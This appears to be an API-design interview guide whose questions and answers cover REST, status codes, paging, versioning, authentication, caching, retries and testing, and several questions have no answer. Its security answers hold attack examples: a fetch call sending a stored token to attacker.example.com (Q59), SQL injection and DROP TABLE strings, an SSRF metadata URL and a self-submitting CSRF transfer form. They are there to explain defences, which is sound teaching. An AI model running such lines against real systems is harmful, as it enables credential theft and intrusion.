### Q1. What is an API?
Subtopic: API Basics

A travel site shows the weather for a destination by calling a weather provider:

```js
const res = await fetch('https://api.example.com/weather?city=Pune')
const { temperature } = await res.json()
```

The site knows only the URL, the parameters and the response fields. The provider can change its database or programming language without the site noticing.

### Q2. What is REST?
Subtopic: REST Principles

An online shop has the resource `/orders/42`. A web page, a mobile app and a partner's script all read it with `GET /orders/42` and remove it with `DELETE /orders/42`. None of them needs to know a special function name such as `fetchOrderById`, because the methods mean the same for every resource.

### Q3. What are the REST constraints?
Subtopic: REST Principles

One request can show most of the constraints:

```http
GET /products/7 HTTP/1.1
Host: api.example.com
Authorization: Bearer <token>

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: public, max-age=60
```

It carries its own credentials (stateless), uses a standard method and URL (uniform interface), says it may be cached (cacheable), and could be answered by a CDN without the client knowing (layered system).

### Q4. What does stateless mean? Can a REST API have login?
Subtopic: REST Principles

Two requests from the same user reach different servers, and both succeed:

```text
GET /cart  Authorization: Bearer <token>  -> server A -> 200
GET /cart  Authorization: Bearer <token>  -> server B -> 200
```

If login state were kept only in server A's memory, the second request would get a 401. The cart itself is stored in the database, which is allowed.

### Q5. Resource vs representation?
Subtopic: REST Principles

The same order, requested in two forms:

```http
GET /orders/42 HTTP/1.1
Accept: application/json

{ "id": 42, "total": "59.90" }

GET /orders/42 HTTP/1.1
Accept: text/csv

id,total
42,59.90
```

There is still only one resource, order 42.

### Q6. REST vs RESTful vs HTTP API?
Subtopic: REST Maturity

```text
POST /getOrder   body: { "id": 42 }          HTTP API, not REST in style
GET  /orders/42  returns JSON                what most people call REST
GET  /orders/42  returns JSON with links     REST as Fielding described it
```

In an interview, saying "our API is level 2: resources, methods and status codes, without hypermedia" is more precise than calling it RESTful.

### Q7. What is the Richardson Maturity Model?
Subtopic: REST Maturity

Cancelling an order at each level:

```text
Level 0  POST /api               { "action": "cancelOrder", "id": 42 }
Level 1  POST /orders/42         { "action": "cancel" }
Level 2  PATCH /orders/42        { "status": "CANCELLED" }  -> 200 or 409
Level 3  the client follows the "cancel" link returned with the order
```

### Q8. What is HATEOAS?
Subtopic: REST Maturity

### Q9. What happens when a client calls an HTTPS API?
Subtopic: API Basics

`curl -v` shows the steps in order (shortened output):

```text
* Host api.example.com:443 was resolved.
* Connected to api.example.com (203.0.113.10) port 443
* SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384
> GET /orders/42 HTTP/2
< HTTP/2 200
< content-type: application/json
```

If it stops before "Connected", suspect the network or a firewall. If it connects but fails before the request, suspect TLS.

### Q10. What are the main HTTP methods?
Subtopic: Safety and Idempotency

A client can ask what a resource supports:

```http
OPTIONS /orders/42 HTTP/1.1
Host: api.example.com

HTTP/1.1 204 No Content
Allow: GET, HEAD, PUT, PATCH, DELETE, OPTIONS
```

`HEAD /reports/9.pdf` is useful too: it returns the `Content-Length` of a large file without downloading it.

### Q11. Safe vs idempotent?
Subtopic: Safety and Idempotency

```text
GET    /orders/42  × 3   nothing changes                 safe and idempotent
DELETE /orders/42  × 3   order gone, same as once        idempotent, not safe
POST   /orders     × 3   may create three orders         neither
```

A `GET /orders/42/delete` link breaks this rule. A crawler or a browser that preloads links could delete data just by visiting.

### Q12. Is `DELETE` idempotent if the second call returns 404?
Subtopic: Safety and Idempotency

```text
DELETE /orders/42  -> 204   order removed
DELETE /orders/42  -> 404   already gone, state unchanged
```

This helps with timeouts: if the first reply is lost, the client can safely repeat the call and treat 404 as success. In contrast, `DELETE /orders/latest` would not be idempotent, because each call removes a different order.

### Q13. `POST` vs `PUT`?
Subtopic: Method Choice

```text
POST /orders            -> 201, Location: /orders/42
POST /orders            -> 201, Location: /orders/43   (a duplicate)

PUT /users/7/avatar     -> 201 the first time
PUT /users/7/avatar     -> 200 or 204 on repeat, still one avatar
```

`PUT` fits when the client already knows the final URL, as with an avatar, a settings page or a file path.

### Q14. `PUT` vs `PATCH`?
Subtopic: Partial Updates

The stored user is `{ "name": "Asha", "phone": "555-0100" }`. A client wants to change only the name:

```text
PUT   /users/7  { "name": "Asha R" }  -> { "name": "Asha R" }                       phone lost
PATCH /users/7  { "name": "Asha R" }  -> { "name": "Asha R", "phone": "555-0100" }  phone kept
```

### Q15. What are the PATCH formats?
Subtopic: Partial Updates

### Q16. Can `GET` have a body?
Subtopic: Method Choice

A search with 200 product IDs and nested filters may not fit in a URL, so put it in a `POST` body:

```http
POST /products/search HTTP/1.1
Content-Type: application/json

{ "ids": [101, 102, 103], "price": { "min": 10, "max": 50 } }
```

The cost is that caches normally do not store `POST` responses, and clients will not retry it automatically. Document that this endpoint only reads data.

### Q17. How do you model an action that is not CRUD?
Subtopic: Method Choice

A partial refund as its own resource:

```http
POST /orders/42/refunds HTTP/1.1
Content-Type: application/json

{ "amount": "15.00", "reason": "DAMAGED" }

HTTP/1.1 201 Created
Location: /orders/42/refunds/3
```

The order can have several refunds, each with its own status, and `GET /orders/42/refunds` lists them. A single `status: "REFUNDED"` field could not express this.

### Q18. What are the status code classes?
Subtopic: Status Code Basics

The first digit is often enough to decide what a client does:

```js
function readResponse(res) {
  if (res.ok) return res.json() // 2xx
  if (res.status === 429 || res.status >= 500) throw new Error('Try again later')
  throw new Error(`Fix the request: ${res.status}`) // the remaining 4xx
}
```

An unknown code such as 499 or 599 is treated as the general code of its class, 400 or 500.

### Q19. Which status codes should you know?
Subtopic: Status Code Basics

The life of one order:

```text
POST   /orders      empty cart         -> 422
POST   /orders      valid              -> 201, Location: /orders/42
GET    /orders/42   ETag still matches -> 304
PUT    /orders      not supported      -> 405, Allow: GET, POST
DELETE /orders/42   already shipped    -> 409
GET    /orders/999                     -> 404
```

### Q20. 401 vs 403?
Subtopic: Error Codes

```text
GET /admin/users   no token              -> 401, WWW-Authenticate: Bearer
GET /admin/users   expired token         -> 401, the client should refresh it
GET /admin/users   valid token, not admin -> 403, logging in again will not help
```

GitHub answers 404 for a private repository you cannot access, so that you do not learn it exists.

### Q21. 400 vs 422?
Subtopic: Error Codes

```text
{ "quantity": 2          -> 400   closing brace missing, not valid JSON
{ "quantity": -2 }       -> 422   valid JSON, but the rule "at least 1" fails
```

The first is usually a bug in the client's code. The second is often a user's mistake, so the response should name the field to correct.

### Q22. 409 vs 412?
Subtopic: Error Codes

```text
POST /users  { "email": "asha@example.com" }      email already used      -> 409
PUT  /users/7  If-Match: "v3"                     current version is "v4" -> 412
```

In the 412 case the client itself stated the condition. Without the `If-Match` header, the same update would have been accepted and overwritten the newer version.

### Q23. 502 vs 503 vs 504?
Subtopic: Error Codes

Nginx is in front of a Node.js service:

```text
502  Node crashed or its port is closed    -> check that the process is running
503  no instance is available, or the service is refusing work -> check deployment and load
504  Node is alive, but a query takes 90 s -> check slow queries and timeouts
```

Nginx waits 60 seconds by default (`proxy_read_timeout`), so failures at almost exactly 60 seconds point to a 504.

### Q24. 301 vs 302 vs 307 vs 308?
Subtopic: Status Code Basics

A client posts an order to an old address:

```text
POST /v1/orders  -> 301 Location: /v2/orders  -> client may send GET /v2/orders, order lost
POST /v1/orders  -> 308 Location: /v2/orders  -> client sends POST /v2/orders with the body
```

For moving API endpoints permanently, 308 is therefore the safer choice.

### Q25. Should errors return 200 with an error in the body?
Subtopic: Error Codes

A payment fails, but the server answers `200 { "success": false }`:

```js
const res = await fetch('/payments', { method: 'POST', body })
if (res.ok) showMessage('Payment complete') // wrong: this runs on failure
```

The dashboard also shows 0% errors while every payment is failing. Returning 402, 409 or 422 with an error body makes both the client and the monitoring correct.

### Q26. Which headers matter most for an API?
Subtopic: Header Usage

```http
POST /orders HTTP/1.1
Host: api.example.com
Content-Type: application/json
Accept: application/json
Authorization: Bearer <token>

HTTP/1.1 201 Created
Location: /orders/42
ETag: "v1"
Content-Type: application/json
```

Forgetting `Content-Type` on the request is a common reason for a 415, or for an empty `req.body` in Express.

### Q27. What is content negotiation?
Subtopic: Header Usage

```http
GET /reports/9 HTTP/1.1
Accept: text/csv, application/json;q=0.8

HTTP/1.1 200 OK
Content-Type: text/csv
Vary: Accept
```

The client prefers CSV (default weight 1) and accepts JSON as second choice (0.8). `Vary: Accept` stops a cache from giving this CSV to a client that asked for JSON.

### Q28. What are good URL naming conventions?
Subtopic: URL Structure

```text
Avoid                         Prefer
GET  /getAllOrders            GET    /orders
POST /createUser              POST   /users
GET  /order/42.json           GET    /orders/42
POST /deleteItem?id=3         DELETE /order-items/3
GET  /Order_Items             GET    /order-items
```

### Q29. Path parameter vs query parameter vs body?
Subtopic: URL Structure

```http
PATCH /orders/42?expand=customer HTTP/1.1
Content-Type: application/json

{ "note": "Leave at the door" }
```

`42` says which order, `expand` says how to show the result, and the body holds the change. By contrast, `GET /orders?token=secret123` would leave the token in every access log and proxy on the way.

### Q30. How deep should nesting go?
Subtopic: URL Structure

```text
GET /users/7/orders      list orders of user 7      good
GET /orders/42           one order, by its own ID   good
GET /users/7/orders/42   what if 42 belongs to user 8?
```

The last form adds a case to handle: the server must check that both IDs match and return 404 if not. The short form still needs an ownership check, but has no such contradiction.

### Q31. How do you represent relationships?
Subtopic: Resource Modeling

The default response stays small, and the expanded one saves a second request:

```text
GET /orders/42
{ "id": 42, "customerId": 7 }

GET /orders/42?expand=customer
{ "id": 42, "customerId": 7, "customer": { "id": 7, "name": "Asha" } }

GET /orders/42?expand=password  -> 400, unknown value
```

### Q32. Should you expose database IDs?
Subtopic: Resource Modeling

A competitor creates an order on Monday (ID 10500) and another a week later (ID 11200), and learns that you received about 700 orders that week. With UUIDs, such as `/orders/3f1c9a52-7b0e-4d7a-9c55-0a6f2f3e8b11`, this is not possible.

If someone gets that URL from a shared screenshot, only the permission check protects the order.

### Q33. Should the API mirror the database tables?
Subtopic: Resource Modeling

```js
// Database row
const row = { id: 7, first_name: 'Asha', last_name: 'Rao', pwd_hash: '<hash>', is_del: 0 }

// What the API returns
const toUserDto = (r) => ({ id: r.id, name: `${r.first_name} ${r.last_name}` })
```

If the two name columns are later merged into one, only `toUserDto` changes. Returning `row` directly would leak `pwd_hash` and tie clients to the column names.

### Q34. How do you design bulk operations?
Subtopic: Bulk and Async Operations

`POST /orders/bulk` with three orders, partial mode, answers 207:

```json
{
  "results": [
    { "index": 0, "status": 201, "id": 101 },
    { "index": 1, "status": 422, "error": "quantity must be at least 1" },
    { "index": 2, "status": 201, "id": 102 }
  ]
}
```

The client corrects and resends only item 1. In all-or-nothing mode, the same input would create no orders and return 422.

### Q35. How do you handle long-running operations?
Subtopic: Bulk and Async Operations

### Q36. How do you handle file uploads?
Subtopic: Bulk and Async Operations

Uploading a 2 GB video without passing it through the API:

```text
1. POST /videos               -> 201 { "id": 9, "uploadUrl": "https://storage.example.com/..." }
2. PUT  <uploadUrl>           -> the browser sends 2 GB directly to storage
3. POST /videos/9/complete    -> 202, a worker scans and converts the file
4. GET  /videos/9             -> { "status": "READY" }
```

Give the upload URL a short life, such as 10 minutes, and limit it to one object key.

### Q37. What date, number and naming formats should an API use?
Subtopic: Data Formats

Why large IDs should be strings:

```js
JSON.parse('{"id": 9007199254740993}').id   // 9007199254740992 - wrong ID
JSON.parse('{"id": "9007199254740993"}').id // "9007199254740993" - correct
0.1 + 0.2                                   // 0.30000000000000004 - avoid for money
```

A price is safer as `{ "amount": 1999, "currency": "EUR" }`, meaning 19.99 euros in cents.

### Q38. Why paginate?
Subtopic: Paging

With 1,000,000 orders of about 500 bytes each, `GET /orders` without paging would return roughly 500 MB. With a default of 20, the response is about 10 KB. Also limit what clients can ask for:

```js
const limit = Math.min(Math.max(Number(req.query.limit) || 20, 1), 100)
```

`?limit=1000000` then returns 100 rows.

### Q39. Offset vs cursor pagination?
Subtopic: Paging

```sql
-- Offset: page 5001 of 20 reads and discards 100,000 rows first
SELECT * FROM orders ORDER BY id DESC LIMIT 20 OFFSET 100000;

-- Cursor: goes straight to the position through the index
SELECT * FROM orders WHERE id < 90210 ORDER BY id DESC LIMIT 20;
```

If a new order arrives while a user reads page 1, offset paging pushes the last item of page 1 to the top of page 2, so the user sees it twice. The cursor query is not affected.

### Q40. What should a paginated response look like?
Subtopic: Paging

The cursor `eyJpZCI6MTAyfQ` is just Base64URL for `{"id":102}`. For `limit=20`, the server decodes it and asks for one extra row:

```sql
SELECT * FROM orders WHERE id > 102 ORDER BY id LIMIT 21;
```

If 21 rows come back, return the first 20 with `hasMore: true`. If 20 or fewer come back, this is the last page.

### Q41. How do you design filtering and sorting?
Subtopic: Query Options

Map public names to known columns, and never put user input into the SQL text:

```js
const columns = { createdAt: 'created_at', total: 'total_amount' }

function orderBy(sort = '-createdAt') {
  const desc = sort.startsWith('-')
  const name = desc ? sort.slice(1) : sort
  if (!Object.hasOwn(columns, name)) throw new Error('Unknown sort field')
  return `ORDER BY ${columns[name]} ${desc ? 'DESC' : 'ASC'}, id`
}
```

`?sort=password` or `?sort=id;DROP TABLE orders` is rejected. The final `id` keeps the order stable when two rows have the same time.

### Q42. What are sparse fieldsets?
Subtopic: Query Options

```text
GET /products?limit=50                   each item has 30 fields, including a long description
GET /products?limit=50&fields=id,name    { "id": 7, "name": "Desk lamp" } for each item
```

This helps a mobile list view that shows only names. The two URLs are cached separately, so many different field combinations lower the cache hit rate.

### Q43. How should error responses look?
Subtopic: Errors and Validation

### Q44. Where should validation happen?
Subtopic: Errors and Validation

Ordering 5 lamps passes through three checks:

```text
API boundary     quantity is an integer of at least 1        -> 422 if not
Business layer   this customer may order at most 3 lamps     -> 422 or 409
Database         CHECK (stock >= 0) on the products table    -> rejects a race
```

Two buyers may both pass the first two checks for the last lamp. Only the database constraint stops stock from going to -1.

### Q45. Should unknown fields be rejected or ignored?
Subtopic: Payload Rules

A client sends a typo:

```http
PATCH /users/7 HTTP/1.1
Content-Type: application/merge-patch+json

{ "phoen": "555-0100" }
```

If unknown fields are ignored, the reply is 200 but the phone number never changes, and the developer wonders why. If they are rejected, the reply is 422 with `"unknown field: phoen"`. The cost of strictness is that a newer client sending a new field to an older server also fails.

### Q46. `null` vs a missing field?
Subtopic: Payload Rules

```js
const has = Object.hasOwn(body, 'phone')

if (!has) keepPhone()                      // {}
else if (body.phone === null) clearPhone() // { "phone": null }
else setPhone(body.phone)                  // { "phone": "555-0100" }
```

A check such as `if (body.phone)` treats the first two cases the same, so users could never remove their number.

### Q47. How do you version an API?
Subtopic: Version Strategies

Two versions in Express, running side by side:

```js
app.get('/v1/users/:id', (req, res) => {
  res.json({ name: 'Asha Rao' })
})
app.get('/v2/users/:id', (req, res) => {
  res.json({ firstName: 'Asha', lastName: 'Rao' })
})
```

Both should call the same service code and differ only in how they shape the response. Otherwise every bug must be fixed twice.

### Q48. What is a breaking change?
Subtopic: Compatibility

```text
"total": 59.9        -> "total": "59.90"          breaking (type changed)
"name"               -> "fullName"                breaking (renamed)
phone optional       -> phone required            breaking (old requests fail)
new response field "currency"                     usually safe
new status "ON_HOLD"                              may break a strict client
```

The last case fails in a client whose `switch` statement throws an error for any unknown status.

### Q49. How do you avoid creating versions?
Subtopic: Compatibility

Replacing `name` with two fields, without a v2:

```text
1. Return "name", "firstName" and "lastName" together
2. Accept either form in requests
3. Log which clients still send only "name", and contact them
4. After the notice period, remove "name"
```

Each step can be deployed on its own, and only the last one can break anybody.

### Q50. How do you retire an API version?
Subtopic: Version Strategies

Every v1 response warns clients before the end date:

```http
HTTP/1.1 200 OK
Deprecation: @1767225600
Sunset: Wed, 01 Jul 2026 00:00:00 GMT
Link: <https://api.example.com/docs/migrate-to-v2>; rel="deprecation"
```

`@1767225600` is a Unix timestamp for 1 January 2026, when v1 became deprecated. It stops working at the `Sunset` date.

### Q51. What is OpenAPI?
Subtopic: API Contracts

### Q52. API-first vs code-first?
Subtopic: API Contracts

A web team and a backend team agree on an OpenAPI file for `GET /orders/{id}` on Monday. The web team starts at once against a mock server generated from the file, while the backend is still being written:

```bash
npx @stoplight/prism-cli mock openapi.yaml
```

With code-first, the web team would wait for the first backend build, or guess the field names.

### Q53. Authentication vs authorization?
Subtopic: Identity and Permissions

Asha logs in with her password and a code, so the system knows she is user 7: authentication. She opens `/orders/42`, which belongs to user 7, and gets 200. She opens `/orders/43`, which belongs to user 8, and is refused: authorization. Her identity was correct in both cases.

### Q54. What are the common authentication methods?
Subtopic: Identity and Permissions

How some of these look on the wire:

```http
Cookie: sid=abc123
X-API-Key: test_key_123
Authorization: Bearer <access-token>
Authorization: Basic YXNoYTpzZWNyZXQ=
```

The Basic value is only Base64 for `asha:secret`, not encryption, so anyone who can see the request can read the password. That is why it needs HTTPS.

### Q55. What is a JWT?
Subtopic: JWT

Anyone can read the payload, with no key:

```js
const token = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI0MiJ9.signature'
const payload = Buffer.from(token.split('.')[1], 'base64url').toString()
console.log(payload) // {"sub":"42"}
```

If an attacker changes `42` to `43`, the signature no longer matches and the server rejects the token.

### Q56. How do you validate a JWT properly?
Subtopic: JWT

With the `jose` library in Node.js:

```js
import { createRemoteJWKSet, jwtVerify } from 'jose'

const keys = createRemoteJWKSet(new URL('https://auth.example.com/.well-known/jwks.json'))

const { payload } = await jwtVerify(token, keys, {
  algorithms: ['RS256'],
  issuer: 'https://auth.example.com',
  audience: 'orders-api',
})
```

It throws an error if the token is expired, or was issued for another API such as `billing-api`. A function that only decodes the token checks none of this.

### Q57. How do you revoke a JWT?
Subtopic: JWT

Per-user token version: the token contains `{ "sub": "7", "ver": 3 }`, and the user's row has `token_version = 3`. When Asha clicks "log out everywhere":

```sql
UPDATE users SET token_version = token_version + 1 WHERE id = 7;
```

Every old token still says 3, while the row says 4, so they are all refused. The price is reading that value on each request, often from Redis.

### Q58. Access token vs refresh token?
Subtopic: Token Handling

```text
12:00  login            -> access A1 (15 min), refresh R1
12:16  API call with A1 -> 401 expired
12:16  refresh with R1  -> access A2, refresh R2; R1 is now used up
12:20  thief uses R1    -> reuse detected: cancel R2 too, Asha must log in again
```

Without rotation, the stolen R1 would keep working until it expired, perhaps for weeks.

### Q59. Where should a browser store tokens?
Subtopic: Token Handling

A harmful script inserted through a comment field can do this:

```js
fetch('https://attacker.example.com/?t=' + localStorage.getItem('token'))
```

With this cookie there is nothing for it to read:

```http
Set-Cookie: __Host-sid=abc123; HttpOnly; Secure; SameSite=Lax; Path=/
```

The script can still send requests while the page is open, so preventing XSS remains necessary.

### Q60. Explain OAuth 2.0 and its main flows.
Subtopic: OAuth and Service Access

A calendar app wants to read your contacts, using Authorization Code with PKCE:

```text
1. App creates a random verifier and sends its hash (the challenge) with the login redirect
2. You log in at the provider and approve "read contacts"
3. The provider redirects back with a short-lived code
4. App sends code + verifier -> receives an access token
```

Someone who steals the code in step 3 cannot use it, because they do not have the verifier. The app never sees your password.

### Q61. RBAC vs ABAC?
Subtopic: Identity and Permissions

```js
// RBAC: the role alone decides
const canApproveByRole = (user) => user.role === 'manager'

// ABAC: properties of the user and the expense decide
const canApprove = (user, expense) =>
  user.role === 'manager' &&
  user.region === expense.region &&
  expense.amount < 10_000 &&
  expense.ownerId !== user.id
```

With RBAC alone, the same rules would need roles such as `manager-eu-under-10000` for every combination.

### Q62. How do you secure service-to-service calls?
Subtopic: OAuth and Service Access

The orders service gets a token meant only for the billing service:

```http
POST /token HTTP/1.1
Host: auth.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=orders&client_secret=<secret>&scope=invoices.create
```

If the returned 5-minute token leaks, it cannot be used on the payroll API, because that service checks the audience, and it cannot read invoices either, because the scope only allows creating them.

### Q63. What are the main API security risks?
Subtopic: Access Flaws

Some of these risks in a small shop API:

```text
GET  /orders/43                         another user's order          (object level)
GET  /admin/users  as a normal user     returns 200                   (function level)
GET  /products?limit=1000000            exhausts memory               (resources)
POST /import {"url":"http://10.0.0.5"}  reaches an internal server    (SSRF)
GET  /v0/users                          forgotten version, no login   (inventory)
```

### Q64. What is broken object-level authorization (BOLA/IDOR)?
Subtopic: Access Flaws

### Q65. What is mass assignment?
Subtopic: Access Flaws

A profile form sends `{ "name": "Asha", "role": "admin" }`:

```js
// Vulnerable: copies every field, including role
Object.assign(user, req.body)

// Safe: only listed fields are used
const { name, phone } = req.body
Object.assign(user, { name, phone })
```

The attacker does not need to see `role` in the form. Guessing it, or spotting it in a response, is enough.

### Q66. What is CORS?
Subtopic: Browser Security

A page on `https://app.example.com` sends a JSON `POST` to another origin. The browser first asks:

```http
OPTIONS /orders HTTP/1.1
Host: api.example.com
Origin: https://app.example.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type

HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST
Access-Control-Allow-Headers: Content-Type
Access-Control-Max-Age: 600
```

Without those headers, the browser blocks the call, although the same request works in curl. The preflight result is cached here for 10 minutes.

### Q67. What is CSRF, and does it affect APIs?
Subtopic: Browser Security

A hidden form on a malicious page submits itself while you are logged in to your bank:

```html
<form action="https://bank.example.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="500">
</form>
<script>document.forms[0].submit()</script>
```

With a `SameSite=Lax` or `Strict` session cookie, the browser does not attach it to this cross-site `POST`, so the bank sees a request without a login.

### Q68. How do you prevent injection?
Subtopic: Injection and SSRF

```js
const name = "' OR '1'='1"

// Vulnerable: the condition becomes  name = '' OR '1'='1'  and returns every user
await db.query(`SELECT * FROM users WHERE name = '${name}'`)

// Safe: the value is sent separately and treated as plain text
await db.query('SELECT * FROM users WHERE name = $1', [name])
```

The safe query simply finds no user with that strange name.

### Q69. What is SSRF?
Subtopic: Injection and SSRF

An "import image from URL" feature receives:

```json
{ "url": "http://169.254.169.254/latest/meta-data/" }
```

This is the metadata address of a cloud machine, and may reveal its credentials. Blocking that text alone is not enough: `http://images.attacker.example.com/` can resolve to the same IP. Check the address after DNS resolution, connect to that checked address, and repeat the check on every redirect.

### Q70. How do you protect sensitive data?
Subtopic: Data and Webhook Protection

```http
GET /users/7 HTTP/1.1
Authorization: Bearer <token>

HTTP/1.1 200 OK
Cache-Control: no-store
Content-Type: application/json

{ "name": "Asha", "card": { "last4": "4242" } }
```

The full card number is never returned, and the matching log line should show `card=****4242` and no token.

### Q71. How do you secure a webhook?
Subtopic: Data and Webhook Protection

```js
import { createHmac, timingSafeEqual } from 'node:crypto'

function isValid(rawBody, timestamp, signature, secret) {
  const expected = createHmac('sha256', secret)
    .update(`${timestamp}.${rawBody}`)
    .digest()
  const received = Buffer.from(signature, 'hex')
  const fresh = Math.abs(Date.now() / 1000 - Number(timestamp)) < 300
  return fresh && received.length === expected.length && timingSafeEqual(received, expected)
}
```

Use the raw bytes. If you parse the JSON and convert it back to text, spacing may change and a genuine signature will fail.

### Q72. How does HTTP caching work?
Subtopic: HTTP Caching

```text
Product image        Cache-Control: public, max-age=31536000, immutable
Product list         Cache-Control: public, max-age=60
User's own profile   Cache-Control: private, max-age=30
Dashboard HTML       Cache-Control: no-cache
Bank statement       Cache-Control: no-store
```

A common mistake is using `no-cache` for a bank statement: the browser may still save a copy on disk.

### Q73. What is an ETag?
Subtopic: HTTP Caching

```http
GET /products/7 HTTP/1.1

HTTP/1.1 200 OK
ETag: "a1b2"
Content-Length: 48000

GET /products/7 HTTP/1.1
If-None-Match: "a1b2"

HTTP/1.1 304 Not Modified
ETag: "a1b2"
```

The second reply sends headers only and saves the 48,000-byte body. If the ETag comes from a stored version number, the server can also skip building the response.

### Q74. How do ETags prevent lost updates?
Subtopic: HTTP Caching

In SQL, the check and the update must be a single step:

```sql
UPDATE products SET price = 25, version = 4
WHERE id = 7 AND version = 3;
```

One changed row means success, with the new `ETag: "v4"`. Zero rows mean someone else updated it first (or it was deleted), so return 412. Reading the version first and updating separately would leave a gap for a second writer.

### Q75. How do you make a slow endpoint faster?
Subtopic: Server Performance

An endpoint takes 900 ms. A trace shows where:

```text
load 50 orders                        40 ms
load customer, one query per order   600 ms   (50 × 12 ms, N+1)
call shipping service                200 ms
serialize                             60 ms
```

Loading all customers in one query (about 15 ms) brings the total to 315 ms. Optimizing the serialization first would have saved at most 60 ms.

### Q76. How do you cache on the server?
Subtopic: Server Performance

```js
async function getDashboard(tenantId, userId) {
  const key = `dashboard:${tenantId}:${userId}`
  const cached = await redis.get(key)
  if (cached) return JSON.parse(cached)

  const data = await loadDashboard(tenantId, userId)
  await redis.set(key, JSON.stringify(data), { EX: 60 })
  return data
}
```

With the key `dashboard` alone, the first user's data would be shown to everybody for 60 seconds.

### Q77. What do HTTP/2 and HTTP/3 improve?
Subtopic: Protocols and Latency

Check which version a server negotiates:

```bash
curl -sI -o /dev/null -w '%{http_version}\n' https://www.example.com/
```

It prints `2` for HTTP/2 or `1.1` for HTTP/1.1. A screen that makes 30 small API calls gains a lot from multiplexing, because browsers typically run only about 6 at a time per host over HTTP/1.1. A client making one large download gains little.

### Q78. Why look at p95 and p99 instead of the average?
Subtopic: Protocols and Latency

100 requests: 98 take 50 ms and 2 take 3,000 ms.

```text
average = (98 × 50 + 2 × 3000) / 100 = 109 ms     looks fine
p95     = 50 ms                                   looks fine
p99     = 3000 ms                                 shows the problem
```

If a page makes 20 such calls, each with a 1% chance of being slow, the chance of at least one slow call is 1 − 0.99²⁰ ≈ 18%.

### Q79. How do you make `POST` safe to retry?
Subtopic: Retries and Timeouts

```http
POST /payments HTTP/1.1
Idempotency-Key: 7c9e6679-7425-40de-944b-e07fc1f90ae7
Content-Type: application/json

{ "orderId": 42, "amount": "59.90" }
```

```text
1st call: key saved, card charged, reply lost in a timeout
2nd call: same key found -> saved 201 returned, no second charge
```

The client must create the key once per payment attempt by the user, not once per HTTP call. A new key on each retry gives no protection.

### Q80. When and how should clients retry?
Subtopic: Retries and Timeouts

```js
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms))

async function getWithRetry(url, attempts = 4) {
  for (let i = 0; ; i++) {
    const res = await fetch(url).catch(() => null)
    const temporary = !res || [429, 502, 503, 504].includes(res.status)
    if (!temporary) return res
    if (i === attempts - 1) throw new Error('Service unavailable')
    const wait = Number(res?.headers.get('retry-after')) * 1000
    await sleep(wait || Math.random() * 500 * 2 ** i) // up to 0.5, 1, 2 s
  }
}
```

The random part stops thousands of clients from retrying at the same moment. `Retry-After` can also be a date, which this short version does not read.

### Q81. What is a circuit breaker?
Subtopic: Failure Isolation

A recommendations service goes down, and each call to it waits for a 3-second timeout:

```text
closed     5 failures in a row            -> open
open       calls fail at once for 30 s    -> page loads without recommendations
half-open  1 test call succeeds           -> closed again
```

Without the breaker, every page takes 3 seconds longer, and the waiting requests can use up the shop's own connections.

### Q82. How do you choose timeouts?
Subtopic: Retries and Timeouts

```text
gateway          10 s
orders service    8 s
payment call      3 s, at most 2 tries = 6 s
```

The inner work ends within 6 seconds, so the orders service can still return a clear error. In Node.js:

```js
const res = await fetch('https://pay.example.com/charges/9', {
  signal: AbortSignal.timeout(3000),
})
```

If the payment call were allowed 30 seconds, the gateway would answer 504 while the service was still working for nobody.

### Q83. How does rate limiting work? Compare the algorithms.
Subtopic: Rate Limits

```text
Fixed window, 100 per minute:
  100 requests at 12:00:59 + 100 at 12:01:00 -> all allowed, 200 in about 2 seconds

Token bucket, capacity 10, refill 2 per second:
  burst of 10 -> allowed; the 11th at once -> 429
  after that  -> 2 per second
  idle 5 s    -> bucket is full again (5 × 2 = 10)
```

### Q84. Rate limiting vs throttling vs quota?
Subtopic: Rate Limits

One API plan may use all three:

```text
Rate limit  10 requests per second     -> the 11th gets 429, Retry-After: 1
Throttling  report jobs: 2 at a time   -> the 3rd waits in a queue
Quota       10,000 requests per month  -> refused until next month or an upgrade
```

At a steady 10 requests per second, the monthly quota would be used up in 1,000 seconds, under 17 minutes, so clients need to watch both limits.

### Q85. What is graceful degradation?
Subtopic: Failure Isolation

```js
const [product, reviews] = await Promise.all([
  getProduct(id),                    // required: a failure fails the page
  getReviews(id).catch(() => null),  // optional: the page hides the section
])
```

When the reviews service is down, customers can still see the product and buy it. Log the hidden failure, or nobody will notice that reviews are missing.

### Q86. How do you test an API?
Subtopic: Testing Practices

An integration test for one endpoint, using Vitest and Supertest:

```js
import request from 'supertest'
import { expect, test } from 'vitest'
import { app } from '../src/app.js'

test('rejects a negative quantity', async () => {
  const res = await request(app)
    .post('/orders')
    .send({ productId: 7, quantity: -1 })

  expect(res.status).toBe(422)
})
```

A unit test would check the quantity rule alone. This one also proves that routing, JSON parsing and error handling work together.

### Q87. Which cases do you cover for one endpoint?
Subtopic: Testing Practices

For `GET /orders/{id}`, with order 42 owned by user 7:

```text
user 7, /orders/42      -> 200, body matches the schema
no token                -> 401
user 8, /orders/42      -> 404 (or 403), the most often forgotten test
user 7, /orders/999999  -> 404
user 7, /orders/abc     -> 400
database stopped        -> 503, no stack trace in the body
```

### Q88. What tools do you use to call APIs?
Subtopic: Testing Practices

The same request in curl and HTTPie:

```bash
curl -i -X POST https://api.example.com/orders \
  -H 'Content-Type: application/json' \
  -d '{"productId": 7, "quantity": 2}'

http POST https://api.example.com/orders productId:=7 quantity:=2
```

In HTTPie, `:=` sends a number, while `=` would send the string `"2"`. curl's `-i` shows the status and headers as well as the body.

### Q89. What do you log and monitor?
Subtopic: Observability

```json
{
  "time": "2025-03-01T10:15:00Z",
  "level": "error",
  "requestId": "req-8f2a",
  "route": "GET /orders/{id}",
  "status": 503,
  "durationMs": 3012,
  "error": "database timeout"
}
```

Log the route pattern, not `/orders/42`, so that all calls to one endpoint can be grouped. A user reporting `req-8f2a` leads you straight to this line. A useful alert is "over 2% of requests failed for 5 minutes" rather than "CPU is at 80%".

### Q90. Liveness vs readiness checks?
Subtopic: Observability

```yaml
livenessProbe:
  httpGet: { path: /livez, port: 3000 }
  periodSeconds: 10
